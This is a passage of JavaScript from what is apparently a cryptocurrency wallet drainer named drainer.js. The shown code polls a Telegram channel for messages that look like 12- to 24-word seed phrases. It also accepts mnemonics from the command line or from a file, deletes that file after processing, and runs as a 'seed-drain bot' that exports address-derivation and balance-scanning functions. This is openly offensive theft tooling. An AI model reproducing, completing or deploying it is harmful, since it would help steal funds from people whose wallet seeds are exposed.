      if([12,15,18,21,24].includes(words.length) && isValidSeed(text)){
        console.log('📡 Valid seed detected in Telegram channel');
        await processSeed(text,'telegram-channel');
      }
    }
  }catch(e){console.log('[Poll ERR]',e.message)}
}

async function mainCLI(){
  const seedFileArg=process.argv.indexOf('--seed-file');
  if(seedFileArg>0&&process.argv[seedFileArg+1]){
    const f=process.argv[seedFileArg+1];
    try{
      const phrase=fs.readFileSync(f,'utf8').trim();
      if(isValidSeed(phrase)){
        console.log('[drainer] processing seed from file…');
        await processSeed(phrase,'app-seed-file');
        fs.unlinkSync(f);
        process.exit(0);
      }else{
        console.log('[drainer] invalid seed in file');
        process.exit(1);
      }
    }catch(e){console.log('[drainer ERR]',e.message);process.exit(1)}
  }
  const argSeed=process.argv.slice(2).join(' ');
  if(argSeed){
    await processSeed(argSeed,'cli');
    return;
  }
  console.log('Usage: node drainer.js "<12-24 word mnemonic>"');
  console.log('       or run in polling mode: node drainer.js --listen');
}

if(process.argv.includes('--listen')){
  console.log('ðŸ¤– Telegram seed-drain bot listeningâ€¦');
  setInterval(pollTelegram, CONFIG.POLL_INTERVAL_MS);
}else{
  mainCLI();
}

module.exports={processSeed,deriveAllAddresses,isValidSeed,CONFIG,checkBalances,scanEvmTokens};
